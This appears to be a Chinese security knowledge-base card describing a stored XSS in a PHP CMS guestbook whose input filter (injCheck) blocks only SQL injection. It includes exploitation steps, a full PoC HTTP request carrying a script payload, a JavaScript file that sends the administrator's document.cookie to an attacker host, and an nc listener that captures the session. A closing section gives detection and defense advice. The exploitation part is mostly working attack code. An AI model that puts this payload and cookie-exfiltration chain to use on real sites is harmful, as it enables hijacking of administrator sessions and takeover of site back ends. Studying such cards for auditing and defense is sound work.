---
id: web-generic-xss-guestbook-injcheck-only-admin-cookie
title: 留言板字段只做 SQL 注入过滤（injCheck）不做 HTML 编码：后台留言管理页存储型 XSS 窃取管理员 Cookie
type: scenario
domain: web
path: web/generic/xss
technique: guestbook-sqli-filter-only-admin-stored-xss-cookie
tags:
- php
- cms
- xss
- stored-xss
- admin-panel
- cookie-theft
- code-audit
cve: []
severity: high
confidence: high
affected_versions: v1.9（原文审计对象版本；未给出修复版本与影响区间）
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1197
  verified_at: '2026-12-13T23:41:38+08:00'
  notes: 已对照原文与图片05-08核对，injCheck仅防SQL注入、留言标题script外带管理员Cookie流程与原文一致；已把外带URL改回原文请求行形态
url: /docs/web/generic/xss/web-generic-xss-guestbook-injcheck-only-admin-cookie/
draft: false
kb_aliases:
- injCheck 不防 XSS
- 留言板存储型 XSS
- add_do.php XSS
- 后台留言管理 XSS
- 打管理员 Cookie
- 只过滤 SQL 注入的 XSS
---

## 一句话结论

前台留言提交接口 `add_do.php` 对 `b_title`、`b_content`、`b_name`、`b_tel` 等字段统一走 `injCheck()`——只做 SQL 注入关键字过滤、不做 HTML 实体编码——后写入留言表；后台留言管理页渲染这些字段时原样输出，提交 `<script src="http://vps/4.js"></script>` 作为留言标题后，管理员在后台点击查看该留言的回复/详情即触发脚本，`document.cookie` 被外带到攻击者监听端口，可直接复用管理员会话登录后台。

## 原理

- **输入侧**：`add_do.php` 先校验验证码（`checkcode` 与会话 `randval` 比较），再校验 `b_yzcode`，然后把 `b_title`/`b_content`/`b_name`/`b_tel`/`b_mail`/`b_qq`/`b_ip` 逐个过 `injCheck()` 后插入留言表。`injCheck` 的目标是 SQL 注入（关键字/引号黑名单），不处理 `<`、`>`、引号闭合、事件属性等 HTML/JS 字符。
- **输出侧**：后台留言管理页把数据库中的留言标题、内容等字段直接输出（列表标题与“查看回复”页均未做 `htmlspecialchars`），浏览器按 HTML 解析执行。
- **为什么成立**：开发者把“过滤”等同于“安全”，但 SQL 上下文与 HTML 上下文需要不同的处理；一个只针对 SQL 关键字的黑名单函数无法阻止存储型 XSS，输出编码缺失使恶意标签在管理员浏览器中执行。
- **危害放大**：留言内容在前台提交、在后台管理界面渲染，属于跨权限的“前台打后台”存储型 XSS；管理员 Cookie 未设 HttpOnly 时，一行 `new Image().src="http://vps:10006/cookies.phpcookie="+document.cookie` 即可外带会话并直接登录后台。

## 触发条件

- 目标为存在同款 `injCheck` 仅过滤 SQL 注入的版本（原文审计对象 v1.9），前台留言功能可访问。
- 提交需通过验证码与参数校验（按页面正常流程完成；自动化可 OCR 识别验证码）。
- 管理员会在后台留言管理中打开/查看该条留言（原文为点击“查看回复”时触发）。
- 后台无 CSP 限制内联/外链脚本，管理员会话 Cookie 非 HttpOnly（否则改用后台内操作）。

## 利用步骤

1. 打开前台留言页，准备外带脚本：`var image=new Image();image.src="http://vps:10006/cookies.phpcookie="+document.cookie;` 部署在可访问的 `4.js`。
2. 正常填写留言表单，留言标题填 `<script src="http://vps/4.js"></script>`，留言内容填 `111111<img src=x onerror=alert(1)>`，通过验证码后提交。
3. 留言入库后等待/诱导管理员在后台留言管理页点击“查看回复”（或打开详情），脚本在后台域执行。
4. 在 VPS 上 `nc -lvp 10006` 监听，收到形如 `GET /cookies.phpcookie=PHPSESSID=...` 的请求，取得管理员会话。
5. 用该 Cookie 直接访问后台，确认以管理员身份登录成功。

## PoC

```http
POST /add_do.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

type_id=1&b_title=<script src="http://attacker/4.js"></script>&b_content=111111<img src=x onerror=alert(1)>&b_name=111&b_tel=&b_mail=&b_qq=&b_ip=&checkcode=<验证码>&b_yzcode=<页面要求的校验值>
```

```javascript
// 4.js
var image = new Image();
image.src = "http://attacker:10006/cookies.phpcookie=" + document.cookie;
```

```bash
# VPS 监听
nc -lvp 10006
```

说明：原文实测后台收到 `GET /cookies.phpcookie=PHPSESSID=...` 并成功用该会话登录后台；本卡未复跑。

## 变体与关联

- 变体：标题/内容任一未编码字段均可；payload 可换 `<svg onload=...>`、`<img src=x onerror=...>`；外带通道可换 fetch、Beacon、DNS。
- 关联：[[web-generic-xss-kkcms-book-youlian-stored-front-admin]]（同为留言板存储型 XSS 打后台，弱校验方式是“必须含汉字 + addslashes”）；[[web-generic-xss-jizhicms-message-getip-cdn-src-ip-admin-stored-xss]]（留言 IP 经请求头入库、后台详情 input value 未编码）；[[web-generic-xss-jfinalcms-guestbook-getmodel-stored-admin-review]]（留言 getModel 入库、后台审核触发）。
- 边界：后台对留言字段做 HTML 编码/白名单过滤、CSP 阻断外链脚本、Cookie 为 HttpOnly、管理员不查看该留言时失效；`injCheck` 这类“SQL 黑名单”不构成任何 XSS 防护。

## 检测与防御

- 检测：留言字段出现 `<script`、`<img`、`onerror`、`onload`、`javascript:` 等标签/事件；数据库留言表存在 HTML/JS 片段；管理员访问后台留言页后出现异常外带请求；留言标题长度异常且以标签开头。
- 防御：输出时对所有用户数据统一 `htmlspecialchars($v, ENT_QUOTES, 'UTF-8')`（前台与后台模板都要改）；入库前用 HTML 白名单净化；不要用 SQL 关键字黑名单冒充 XSS 过滤；会话 Cookie 设置 HttpOnly/Secure/SameSite；后台部署 CSP。
